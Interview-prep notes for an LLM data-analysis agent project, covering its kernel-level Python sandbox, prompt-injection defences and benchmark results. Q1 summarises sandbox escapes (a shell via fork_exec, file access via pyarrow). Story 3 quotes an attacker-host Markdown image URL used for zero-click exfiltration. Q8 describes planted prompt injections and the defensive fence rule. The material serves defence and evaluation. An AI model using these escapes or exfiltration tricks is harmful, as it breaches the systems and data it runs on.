# Resume bullets, pitch and interview prep

Talking points for presenting this project in an AI-engineer interview. Every factual claim
below comes from the code or from [README.md](../README.md), [CHANGELOG.md](../CHANGELOG.md),
[design-decisions.md](design-decisions.md), [review.md](review.md), [review-2.md](review-2.md),
[sandbox.md](sandbox.md), [integration-notes.md](integration-notes.md) and
[eval-runbook.md](eval-runbook.md), and carries a pointer you can open.

> **Live-model numbers come from one run per arm** (README *Results*, [the summary](results/2026-11-20-summary.md),
> runs of 2026-11-14, 2026-11-19, 2026-11-20 and 2026-12-02). All arms use 3 L3 judge samples except haiku
> and semantic-embedding (1). Three runs of the control put the minimum detectable delta (MDD) of
> one run against another at 10.6 pp overall and 45.2 pp on L3 ([variance](results/2026-12-02-variance.md)),
> and no arm's delta exceeds it, so quote the differences as signals, not settled effects.

Offline numbers that *are* measured (README *Results* and CHANGELOG *Measured offline*): the full
test suite passes (run `make test` for the current number), 94.2% branch coverage (`sandbox/` 99.4%, `core/loop.py` 100%), the oracle agent at 100% on
the 64 gradable tasks, the escape fuzzer at 500 of 500 snippets blocked or killed, and 24 of 24
UI e2e checks.

---

## 1. Resume bullets (AI engineer)

Each bullet is two lines. The numbers are in the table below the bullets.

- Built an 80-task agent benchmark (seeded data, generator-computed ground truth, rubric-judged
  tier, CI gate); Sonnet scores **91.0%** at **$0.053**/task, **$0.045** (-15%) with prompt caching.
- Confined LLM-written Python with seccomp-bpf and Landlock, closing the **2 escapes** a red-team
  review found and **8 gap classes** an escape fuzzer found; the fuzzer now blocks 500/500 snippets.
- Ran **8 experiment arms** as flag A/Bs on the same tasks (model, critic, semantic layer, routing,
  structured reports): critic, semantic layer and structured reports showed no gain or a loss.

### Where each number comes from

| Number | Source |
|---|---|
| 91.0%, $0.053/task | [the summary](results/2026-11-20-summary.md) Overview, row *baseline / sonnet* (the 2026-11-19 control, 3 L3 judge samples, re-scored with #43: 71 of 78 graded tasks) |
| $0.045 (-15%) with prompt caching | [the cache summary](results/2026-12-02-cache-summary.md), row *sonnet-cache*: 0.85× the control's $/task, cache hit 43.5% → 69.1%, the same 71 tasks passed (89.9% of 79 graded) |
| 8 experiment arms | haiku, sonnet, critic-off, semantic-bm25 / -embedding / -hybrid, routing-on, structured-on: the full-benchmark rows of [the manifest](results/2026-11-20-manifest.tsv) (plus the 16-task pii-guard-on arm) |
| 2 escapes, 8 gap classes | [review.md](review.md) H1/H2; CHANGELOG 0.1.0 *Sandbox*, "eight classes of gap, all now closed" |
| no gain or a loss | README *Results*: critic-off -3.5 pp at 0.70× cost; semantic -1.2 / -6.2 / -8.7 pp; structured -8.7 pp |

Rules before quoting a value (runbook, *Reading the results*):

- One L3 or ADV task is 6.25 pp, and one L1 or L2 task 4.2 pp. Each arm ran once, against an
  MDD of 10.6 pp overall (L2 16.5 pp, L3 45.2 pp, L2 + L3 20.6 pp) from three control runs, so do
  not put a delta on a resume as a precise effect.
- haiku and semantic-embedding were graded with 1 L3 judge sample, every other arm with 3, so
  those two L3 deltas are not like-for-like.
- 10 of the 16 L3 tasks changed outcome across three runs of the same config; the L3 MDD is
  7 tasks, so no L3 delta in the README is a finding.
- On adv_15 / adv_16 the judge refused to grade in 8 of 9 arms. Since #43 those tasks are
  ungraded (out of accuracy), so arms have 78 to 80 graded tasks; numbers from before #43 (88.8%
  for the control) counted refusals as failures and are not comparable.
- The real judge agrees with the 24 hand-labelled reports on every verdict (κ 1.000) and on
  95.6% of rubric points (κ 0.912). Only 8 of the 24 are passing reports.

---

## 2. The 90-second pitch

About 220 words, which is 90 seconds at a normal pace.

> I built an agent that answers plain-English questions about a CSV, Parquet, SQLite or DuckDB
> file. It inspects the schema, writes SQL and Python, runs them in a sandbox, has a second model
> check the answer, and returns a Markdown report with charts. The loop is hand-written on the
> Anthropic Messages API, so I control every point where model output becomes an action.
>
> Three things make it more than a demo. First, the model's code is untrusted. A red-team review
> broke my Python-level guards twice, once with a shell and once with arbitrary file reads, so I
> added kernel enforcement, seccomp and Landlock, then wrote a grammar-based fuzzer that found
> eight more classes of gap. All are closed, and 500 of 500 fuzz snippets are now blocked.
>
> Second, quality is measured. There are 80 benchmark tasks over seeded data with generated
> ground truth, including an adversarial tier with prompt injections hidden in cells, headers and
> file names. CI makes no API calls, and every feature ships behind a flag, so each can be A/B'd
> on the same commit.
>
> Third, I measure features instead of assuming they help. On the live run Sonnet scored 91.0%
> at about five cents a task, and the critic, the semantic layer and structured reports showed
> no gain or a loss, so they stay behind flags that default to off. I wrote down what I'd change
> for multi-tenant use, mainly per-job container isolation and a shared job store.

---

## 3. Eleven likely interview questions

### Q1. How is the Python sandbox designed, and why those layers?

Each `run_python` call starts a fresh interpreter in its own session. The child sets its own
rlimits (no `preexec_fn`, review M7) and a scrubbed environment, then installs a **seccomp-bpf**
filter and a **Landlock** ruleset just before user code runs. A 60 s process-group kill and
`PR_SET_PDEATHSIG` bound its lifetime. The Python-level guards (audit hook, import allowlist,
socket patch) stay, but they are speed bumps: review H1 reached `/bin/sh` through
`_posixsubprocess.fork_exec` with no import and no audit event, and H2 read and wrote arbitrary
files through pyarrow's C++ I/O. Only the kernel layers are the boundary. SQL is separate:
single-statement `SELECT`/`WITH`/`EXPLAIN` allowlist confirmed by DuckDB's parser, a read-only
database, external access off with the configuration locked, a 30 s timeout and a 200-row cap.
([sandbox.md](sandbox.md), [review.md](review.md) H1/H2)

### Q2. What does the sandbox *not* protect against, and why not a container per call?

The child runs as the same Unix user. seccomp is a deny list, so unlisted syscalls below 463 are
allowed. `stat` works on any path, and nothing caps the number of files in the work dir. Landlock
is best effort: kernels before 5.13 and some gVisor setups lack it; the run continues, and the
parent process logs one `sandbox confinement degraded` warning so the operator sees it. A container or gVisor per call is the right boundary for
hostile multi-tenant use, but it needs a container runtime inside the service, a cold start on
every call, and a deployment model Cloud Run does not offer. Kernel self-confinement closed the
two real holes (no exec, no arbitrary file I/O) for 1.4 to 2.2 ms per call. The honest answer is
that the current design suits a trusted-operator, single-tenant service. ([sandbox.md](sandbox.md)
*Known gaps*, *What is NOT protected against*; [sandbox-performance.md](sandbox-performance.md))

### Q3. Why a separate critic instead of asking the model to double-check itself?

The critic is its own call with its own prompt. It sees only the draft, the SQL or code that
ran, and the result tables, not the planner's reasoning (`core/critic.py`). A model that rereads
its own chain of thought tends to ratify it, while a clean context catches wrong joins, double
counting and unsupported claims more often. That is the design argument, and on this benchmark
the data does not back it: with `AGENT_MAX_CRITIC_ROUNDS=0` accuracy was 87.5% against 91.0%
(two L3 tasks and one L2 task) for 0.70× the cost. The critic intervened on 6.2% of tasks and 80%
of those ended up passing. A 2-task L3 move is within the run-to-run variation I measured, so the
critic's benefit is at most a few tasks, at 1.4× the cost.
([design-decisions.md](design-decisions.md) decision 2; [eval-runbook.md](eval-runbook.md))

### Q4. What are the critic's failure modes?

- **Correlated blind spots:** it shares a model family with the planner.
- **Cost:** one extra call per round, up to `AGENT_MAX_CRITIC_ROUNDS` (default 2).
- **It fails open:** unparseable output counts as `pass` and the run ends
  `completed_with_issues`, so a flaky critic cannot wedge a run (`parse_verdict`, review L11).
- **The deterministic check never vetoes.** With structured reports on, `check_consistency()`
  flags headline numbers that are not key numbers and key numbers no tool output contains. It
  only informs the critic, because formatting (`$1.2M` against `1234567.89`) makes false
  positives unavoidable.
- **Not yet measured:** how often the critic flips a correct answer.

### Q5. How is the eval built, and why can you trust the ground truth?

There are 80 tasks (24 L1, 24 L2, 16 L3, 16 ADV) over seeded synthetic data. The generator
computes each expected value from the CSVs as written to disk, and a test regenerates everything
byte for byte. Each L3 task investigates a planted pattern, and a guard aborts generation if the
pattern stops holding. Each task runs in a forkserver child in its own process group, and a
timeout kills the group, because `asyncio.wait_for` on a thread only stops *waiting*. L1, L2 and
the rule-checked part of ADV are graded without a model. L3 is graded by judge 2.0.0, which must
quote the report sentence behind each rubric point and gets credit for a figure only if it is
also in `key_numbers`. CI makes no API calls: the oracle agent must score 100%, and a dry run of
the real loop and sandbox runs with a scripted LLM, then again with every flag on.
([benchmark.md](benchmark.md), `eval/isolation.py`)

### Q6. Can you trust the numbers you do have? What is not measured?

The live numbers are single runs, and the arms mix 3 and 1 L3 judge samples, so I quote
the differences as signals, and I measured how big a signal has to be. The control config ran
three times: 91.0%, 89.9%, 85.0% (mean 88.6% ± 3.2 pp), with 13 of 78 graded tasks changing
outcome, 10 of them among the 16 L3 tasks. `eval variance` pools each task's pass/fail variance
across the runs (the across-run std lets opposite flips cancel) and turns it into a minimum
detectable delta at alpha 0.05 and 80% power: 10.6 pp overall for one run against one run
(8 tasks), 16.5 pp on L2, 45.2 pp on L3 (7 of 16 tasks), and 20.6 pp on the 40 L2 + L3 tasks.
No arm clears it: the largest full-benchmark losses, -8.7 pp, pass the bare alpha 0.05 cutoff
(7.4 pp) but not the MDD, so I call them likely, not measured. L1 and ADV had no flips in three
runs, so their MDD is not estimable, and the PII guard's +1 ADV task stays a direction. The oracle's 100% checks the harness, not
the agent, and it covers 64 of 80 tasks because L3 needs a judge. BM25 retrieval scores 1.000
top-1 on the 33 benchmark cases, but the vocabulary was tuned with those cases in view: on the 10
held-out paraphrases it is 0.600 top-1, 0.900 top-3 and 0.758 MRR. The judge's agreement with
humans was measured on 24 hand-labelled reports: every verdict agrees (κ 1.000) and 95.6% of
rubric points (κ 0.912), but only 8 of them are passing reports. With 16 L3 tasks the L3 MDD is
45 pp, so the next step is more L3 tasks or more runs per arm, not finer reading of one run.
Judge 2.0.0 and planner 1.2.0 both change L3 scores, so
no earlier run is comparable. ([README.md](../README.md) *Results*, [the variance report](results/2026-12-02-variance.md),
[CHANGELOG.md](../CHANGELOG.md), integration notes *Still open at v0.1.0*, items 1 to 6)

### Q7. What are the trade-offs of model routing?

A Haiku call at `low` effort labels the question L1, L2 or L3 from the question plus a schema
summary, and the tier picks the working model. The run escalates one tier after a second critic
`revise` or when the same tool errors twice in a row, and each escalation grants one extra turn
so `max_turns` cannot block the retry. Trade-offs:

- The router is one more call, and a confident misroute to a cheap tier may never trigger
  escalation. The critic is not routed.
- With the default config, routing changes nothing: `AGENT_MODEL_L1/L2/L3` default to
  `AGENT_MODEL`. The experiment sets L1 to Haiku and L2/L3 to Sonnet.
- I rejected "always try cheap first": it pays twice on every hard question.
- Human approval denials never escalate. That was a real bug (story 2).
- The result I wanted was a cost ratio well below 1.00× with the accuracy delta inside noise.
  Measured, with 3 judge samples: -2.6 pp (within noise) at 0.98× cost, so routing saved almost
  nothing. The first run had shown 0.90× for -6.2 pp with L3 at 37.5%; the re-run's L3 was
  68.8%, which is how much one arm moves between runs. ([model-routing.md](model-routing.md))

### Q8. How do you defend against prompt injection?

Mitigation, then guarantees. Tool output reaches the model inside a `<tool_output … trust="untrusted">`
fence, and the system prompt says nothing inside it is an instruction. Delimiter look-alikes are
neutralised case- and whitespace-insensitively (`_DELIMITER_RE`, review M1), and the same rule
guards the router's schema summary, the critic's inputs and memory's `<prior_insights>` block. I
do not rely on the fence, because the model can still obey. The guarantees are controls that
hold if it does: a read-only database, no sockets in the sandbox, row caps, approval gates for
`run_python` and large queries (opt-in, `AGENT_APPROVAL_ENABLED`), and a UI that renders no images from untrusted Markdown. The
ADV tier (16 tasks) plants injections in cell text, a column header and a file name, plus PII,
write attempts and exfiltration URLs, and a task passes only if the rule checks, the judge and
the legitimate part of the answer all pass. Known gaps: the MCP server's `structuredContent`
carries raw rows outside the fence (review-2 L2), and the ADV set is small and English-only. I
The live Sonnet control passes 12 of the 14 ADV tasks the judge graded (85.7%): it exported
customer contact lists on both PII tasks, and the judge refused to grade both exfiltration
tasks, which I now score as ungraded rather than failed. So I added an output control,
`AGENT_PII_GUARD_ENABLED`, which masks emails and phone numbers in bulk and card numbers always,
in tool output and the report. On the same 16 ADV tasks it scored 92.9% to the control's 85.7%
(13 vs 12 of 14 graded): adv_05 flipped to a pass. adv_06 still failed, because the agent listed
customer names, which the guard does not detect (story 6 below).
([design-decisions.md](design-decisions.md) decision 5)

### Q9. What would you change to run this at scale (many tenants, real warehouses)?

From the documented limits, in order of risk:

1. **Isolation:** one Firecracker or gVisor sandbox per job with `--network none`, a UID per job,
   and a read-only root. Keep today's layers inside it.
2. **State:** the job store and approval broker are per-process (review L14), so the deploy docs
   pin one uvicorn worker and `--max-instances 1`. Move to Postgres and a real queue, with
   durable approvals and checkpointed `AgentState` so a restart resumes instead of
   `mark_interrupted`.
3. **Tenancy:** the API has no auth; Cloud Run IAM is the only boundary (review L1). Add auth,
   per-tenant artifact directories (L2) and per-tenant memory (L9).
4. **Reliability:** a job-level wall-clock timeout (L15) and `Retry-After`-aware retries (L16).
5. **Data:** warehouse connectors behind the same `run_sql(query) -> SqlResult` contract, with
   byte estimates replacing `EXPLAIN` rows in the approval gate.

### Q10. What would you do with another month?

Measurement first, then hardening, then breadth (README roadmap, integration notes *Still open*):

1. Repeat every arm several times ([eval-runbook.md](eval-runbook.md)) and report ranges: the
   MDD from three control runs is 10.6 pp overall and 45.2 pp on L3, larger than any arm's delta.
2. Grow the calibration set past 8 passing reports so borderline L3 grading is tested, and
   find out why the judge refuses the exfiltration tasks.
3. Measure embedding and hybrid retrieval offline (the end-to-end sweep moved
   `AGENT_SEMANTIC_HYBRID_WEIGHT` to 0.8, inside noise); close the gap on held-out paraphrases
   (4 of 10 miss top-1).
4. Verify the sandbox on Cloud Run gen2 (Landlock and seccomp under gVisor), and turn the
   parent-side "confinement degraded" log line into a startup self-check.
5. Build a harder benchmark: messy real schemas, Parquet and SQLite inputs, multi-turn
   injections, and a held-out set kept out of the repo.

### Q11. You built a semantic layer. Why is it off by default?

Because I measured it, and it never beat the control. The layer retrieves metric definitions
(BM25, embeddings, or a hybrid of both) and puts them in the prompt. I tried seven configurations.
Over all 80 tasks, BM25 lost 6.2 pp, embedding 1.2 pp and hybrid at weight 0.5 lost 8.7 pp,
mostly on L3. A weight sweep on the 40 L2 + L3 tasks rose from 70.0% at 0.2 to 82.5% at 0.8 and
never fell, so I made 0.8 the default weight. Then I ran the tuned weight on the full benchmark:
87.3%, -3.7 pp against 91.0%, at 0.89× the cost. That is within noise (the MDD is 10.6 pp), so
the honest summary is "no measurable gain", not "it hurts". My hypothesis, not measured: the
benchmark's schemas are small and well named, so the model rarely needs a glossary; the layer
should earn its place on messy warehouse schemas, which this benchmark does not have. It ships
behind `AGENT_SEMANTIC_LAYER_ENABLED`, off. ([README.md](../README.md) *Results* §3,
[semantic-layer.md](semantic-layer.md))

---

## 4. The five hardest integration bugs (STAR), plus one measured feature

The branches behind PRs #1–#33 were built in parallel against a written contract and merged in eight rounds
([integration-notes.md](integration-notes.md)). Each bug below passed on its own branch. Stories
1 to 3 surfaced while merging; stories 4 and 5 were found by the hostile review of the merged
tree. Each story is under 120 words, evidence line included.

### 1. The forkserver child that read yesterday's environment

**S:** Eval hardening (#10) ran each task in a forkserver child. The approval branch (#11)
added `test_eval_auto_approves_gated_steps_by_default`, which passed alone and failed in the suite.
**T:** Find why a test's `AGENT_*` setting was ignored.
**A:** A forkserver child inherits the environment of the fork server, started once by the first
task, and `get_settings()` was cached in its preload. I made `run_in_subprocess` snapshot
`os.environ` per task; the child applies it and calls `get_settings.cache_clear()`.
**R:** Later config changes reach every task.
*Evidence:* `eval/isolation.py:_apply_env`, `tests/eval/test_isolation.py`.

### 2. A human's "no" escalated to a pricier model

**S:** Routing (#9) escalates a tier after the same tool fails twice. Approval (#11) returns a
denial to the model as an error tool result.
**T:** Explain why denying two `run_sql` calls switched to a stronger model.
**A:** The two features shared one signal, `is_error`, so a human denial counted as model
failure. I made the loop skip records carrying `data["approval"]` when counting repeated errors,
and added a combined test.
**R:** Denials never escalate (stated in the README). The 64-case dry-run flag matrix came from this class of bug.
*Evidence:* `core/loop.py:_check_repeated_tool_errors`, `test_human_denials_do_not_escalate`.

### 3. A security fix reopened by a merge with no conflict

**S:** Review M2 made Markdown images inert in the UI, because a browser fetches
`![x](https://attacker/?d=…)` with no click. The UI rewrite (#14), written earlier, merged cleanly.
**T:** Re-audit every review fix on the merged tree.
**A:** #14 re-emitted `![alt](url)` for any non-artifact image, restoring the hole, and M2's test
still passed because it tested the old helper. I added `report_parts()`, which charts only this
job's own `/artifacts/` URLs, and applied it to every Markdown surface.
**R:** One test (`test_no_untrusted_images.py`) now covers all surfaces.

### 4. The sandbox child that outlived its killed task

**S:** Eval kills a timed-out task with `killpg`, and its docstring promised grandchildren die
with it. `run_python` starts its child with `start_new_session=True`.
**T:** Check the claim in the post-merge review.
**A:** A task whose `run_python` slept was killed at 6 s, and `bootstrap.py` kept running with its
timeout enforcer dead. The child now sets `PR_SET_PDEATHSIG(SIGKILL)` and exits if its parent pid
changed; failure is fail-closed.
**R:** `test_child_dies_with_its_parent` fails on the old code.
*Evidence:* review-2 M3, `sandbox/_child/sitecustomize.py`.

### 5. A budget cap that could not see the expensive tasks

**S:** `eval run --budget-usd` sums each result's cost before starting the next task. Process
isolation (#10) returns nothing when a task times out.
**T:** Probe the cap with a task that hangs after one paid call.
**A:** The timed-out task recorded $0, so the cap never tripped, and the default 300 s timeout
makes these the dearest tasks. I added a per-task `SpendMeter` that writes to a
`multiprocessing.Value` the parent still holds after the kill.
**R:** `test_budget_counts_the_spend_of_timed_out_tasks` fails on the old code.
*Evidence:* review-2 M2.

### 6. Two PII leaks in the eval output, one guard, +7.1 pp on ADV

**S:** Reading the live control's ADV outputs, I found two PII leaks: adv_05 wrote 39
customers' emails and phones to a CSV, and adv_06 printed 24 customers' contact details.
**T:** Stop bulk contact data leaving the agent, without a model call, and measure it.
**A:** I built `core/pii_guard.py` (flagged): it masks emails and phones above 3 per output and
Luhn-valid card numbers always, in tool output and the report, plus a 16-task ADV-only arm.
**R:** ADV 85.7% → 92.9% on the same 16 tasks (+7.1 pp, 1 task), the one feature that scored
above the control. One task is within noise; adv_06 still fails on names.
*Evidence:* [the ADV summary](results/2026-11-20-adv-summary.md), [pii-guard.md](pii-guard.md).

---

## 5. Claims you can and cannot make today

| Can say (measured) | Cannot say yet |
|---|---|
| Sonnet 5.5 scores 91.0% of the graded tasks (L1 100%, L2 95.8%, L3 75.0%, ADV 85.7%) at $0.053/task; Haiku 82.3% at 0.12× the cost | That any difference between arms holds across repeated runs |
| Critic off: 87.5% (-3.5 pp) at 0.70× cost. Semantic layer and structured reports: no gain or a loss. Routing: -2.6 pp at 0.98× cost | That the critic, semantic layer or routing never help (one benchmark, one run each) |
| The real judge agrees with 24 hand-labelled reports on every verdict (κ 1.000) and 95.6% of rubric points (κ 0.912) | How the judge does on borderline reports (only 8 of the 24 pass) |
| The full test suite passes (run `make test` for the current number), 94.2% coverage, oracle 100% on 64 gradable tasks | Whether the agent passes the exfiltration tasks: the judge refused to grade them in 8 of 9 arms (and in the PII-guard re-run) |
| Fuzzer: 500 of 500 blocked or killed; 88 of 500 got through before the fixes | That the PII output guard reliably improves ADV: +7.1 pp is one task in one run, and adv_06 still fails on names |
| 2 High and 8 Medium (review) plus 4 Medium (review 2) findings fixed, each with a regression test | Embedding or hybrid retrieval quality outside the benchmark |
| BM25 top-1 1.000 on 33 tuned cases, 0.600 on 10 held-out paraphrases | Anything about Cloud Run, or the embeddings image |
| PII guard: ADV 85.7% → 92.9% on the same 16 tasks (+7.1 pp, 1 task) | |
| Prompt caching: $0.053 → $0.045 per task (0.85×), cache hit rate 43.5% → 69.1%, same 71 tasks passed | That caching saves 15% on every workload: it depends on how many turns a task takes |
| Three runs of the control config: 91.0%, 89.9%, 85.0%; 13 of 78 tasks changed outcome (10 of 16 L3). MDD one run vs one: 10.6 pp overall, 45.2 pp L3 | That any single arm's delta is real: none exceeds the MDD |
| Opus 5.5: 92.5% at $0.114/task (2.15× the control), +1.5 pp, within noise | That Opus is more accurate than Sonnet on this benchmark |
| Hybrid semantic weight: L2 + L3 accuracy 70.0% → 82.5% from weight 0.2 to 0.8, never falling; default now 0.8 | That 0.8 beats 0.5: the spread is inside the 20.6 pp MDD |
| Semantic layer: 7 configurations tried, none beat the control; the tuned weight 0.8 scores 87.3% on all 80 tasks (-3.7 pp, within noise) at 0.89× cost, so the layer stays off | That the layer hurts, or that it would not help on messier schemas |
| External tasks (UCI Bank Marketing, 10 tasks): 80.0%, all 8 L1/L2 passed, $0.033/task | Anything beyond "no large drop": 10 tasks, and the 2 L3 rubrics expect bands the questions do not name |
| Real spend for the 18 published arms: $67.60, plus $0.44 for judge calibration | |
